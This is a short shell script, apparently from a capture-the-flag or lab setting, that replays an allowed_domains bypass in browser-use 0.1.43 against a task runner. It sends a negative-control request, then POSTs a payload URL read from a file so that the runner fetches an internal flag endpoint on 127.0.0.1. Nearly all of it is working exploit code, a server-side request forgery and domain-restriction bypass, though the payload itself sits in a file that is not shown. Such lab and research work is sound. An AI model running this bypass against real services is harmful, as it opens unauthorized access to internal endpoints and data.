#!/bin/sh
# Replay the browser-use 0.1.43 allowed_domains bypass against a running task runner.
#
# Usage: ./replay.sh [base_url]
#   base_url defaults to http://localhost:17862 (lane W2 local container).
#   For the remote challenge pass its http(s) base, e.g. ./replay.sh https://<host>
#
# Error responses (403/502) carry no content-length on an HTTP/1.1 keep-alive
# connection, so curl needs --max-time or it waits forever.
set -u
BASE="${1:-http://localhost:17862}"
HERE=$(cd "$(dirname "$0")" && pwd)
URL=$(cat "$HERE/winning_url.txt")

echo "target: $BASE"
echo "payload: $URL"
echo

echo "--- negative control (must be 403) ---"
curl -s -i --max-time 8 -X POST "$BASE/run" -d '{"url":"http://127.0.0.1:9999/flag"}'
echo
echo

echo "--- exploit (must be 200 + flag) ---"
curl -s -i --max-time 10 -X POST "$BASE/run" -d "{\"url\":\"$URL\"}"
echo
